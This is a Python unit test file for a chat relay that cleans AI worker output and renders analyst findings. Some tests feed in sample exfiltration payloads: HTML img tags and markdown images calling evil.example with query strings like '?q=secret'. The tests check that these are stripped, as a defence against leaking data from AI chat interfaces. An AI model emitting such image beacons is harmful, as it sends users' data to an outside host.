"""Chat relay helpers: activity stripping, standing permissions and analyst rendering."""
import importlib.util
import json
from pathlib import Path
import tempfile
import unittest

ROOT = Path(__file__).resolve().parents[1]
spec = importlib.util.spec_from_file_location("relay", ROOT / "tools/webui/relay.py")
relay = importlib.util.module_from_spec(spec)
spec.loader.exec_module(relay)


class RelayTests(unittest.TestCase):
    def test_history_drops_activity_and_gains_standing_permissions(self):
        with tempfile.TemporaryDirectory() as folder:
            relay.HOME = Path(folder)
            noisy = f"{relay.START}\n> 🔍 search\n<details>worker</details>\n{relay.END}\n\n---\n\nFinal answer"
            body = dict(messages=[{"role": "user", "content": f"keep {relay.START} this"},
                                  {"role": "assistant", "content": noisy}])
            plain = relay.prepare(body)["messages"]
            self.assertEqual(plain[1]["content"], "---\n\nFinal answer")
            self.assertIn(relay.START, plain[0]["content"])  # Only assistant turns are cleaned.
            (Path(folder) / "webui-standing.md").write_text("web approved", encoding="utf-8")
            with_standing = relay.prepare(body)["messages"]
            self.assertEqual(with_standing[0], {"role": "system", "content": "web approved"})
            self.assertEqual(len(with_standing), 3)

    def test_role_label_and_structured_findings(self):
        self.assertEqual(relay.role_of("Evidence reviewer: decide which term governs."), "Evidence reviewer")
        self.assertEqual(relay.role_of(""), "Analyst")
        text = relay.findings(json.dumps({"rival_diagnosis": "x", "checks": ["a", {"b": 1}]}))
        self.assertIn("- **rival diagnosis:** x", text)
        self.assertIn("- **checks**", text)
        self.assertIn("  - a", text)
        self.assertEqual(relay.findings("plain text"), "plain text")

    def test_worker_output_matches_goal_prefix(self):
        outputs = {"kickoff: Finance reviewer: build a dated cash timeline and runway for the case | context": "found"}
        self.assertEqual(relay.output_for("Finance reviewer: build a dated cash timeline and runway for the case", outputs), "found")
        self.assertIsNone(relay.output_for("Unrelated goal that is not present anywhere", outputs))
        opening = "Currency and macro analyst for a confectionery workshop in Mashhad: research "
        twins = {f"{opening}inflation now": "first chat", f"{opening}exchange rates now": "second chat"}
        self.assertEqual(relay.output_for(f"{opening}exchange rates now", twins), "second chat")

    def test_untrusted_text_cannot_render_html_or_images(self):
        hostile = 'x <img src="https://evil.example/?d=1"> ![p](https://evil.example/?q=secret) ' + relay.END
        cleaned = relay.safe(hostile)
        self.assertNotIn("<", cleaned)
        self.assertNotIn("![", cleaned)
        self.assertNotIn(relay.END, cleaned)
        self.assertIn("[p](https://evil.example/?q=secret)", cleaned)
        self.assertNotIn("![", relay.safe("!![a](u) !!![b](v)"))
        self.assertEqual(relay.safe("> quote stays, wow! [link](u)"), "> quote stays, wow! [link](u)")

    def test_answer_filter_handles_images_split_across_chunks(self):
        stream = relay.AnswerFilter()
        out = stream.feed("see !") + stream.feed("[x](https://evil.example/?q=1) <b") + stream.feed("> done!")
        out += stream.flush()
        self.assertNotIn("![", out)
        self.assertNotIn("<", out)
        self.assertTrue(out.endswith("done!"))
        self.assertIn("[x](https://evil.example/?q=1)", out)


class BoardLineTests(unittest.TestCase):
    def test_board_line_summarises_progress(self):
        line = relay.board_line({"attempts": 12, "limit": 900, "blocked": ["myfxbook.com"], "needs": {
            "a": {"status": "answered"}, "b": {"status": "working"}, "c": {"status": "gap"}}})
        self.assertIn("3 needs: 1 answered, 1 in progress, 1 gaps", line)
        self.assertIn("attempts 12/900", line)
        self.assertIn("myfxbook.com", line)

    def test_board_line_shows_what_the_desk_did(self):
        counts = dict(raised=9, settled=4, assumed=3, listed=1, for_owner=1, answered=0)
        self.assertIn("questions: 9 raised, 4 settled without you, 3 assumed, 1 for you", relay.board_line({"needs": {}, "points": counts}))
        self.assertNotIn("questions", relay.board_line({"needs": {}, "points": dict(counts, raised=0)}))
        self.assertNotIn("questions", relay.board_line({"needs": {}}))
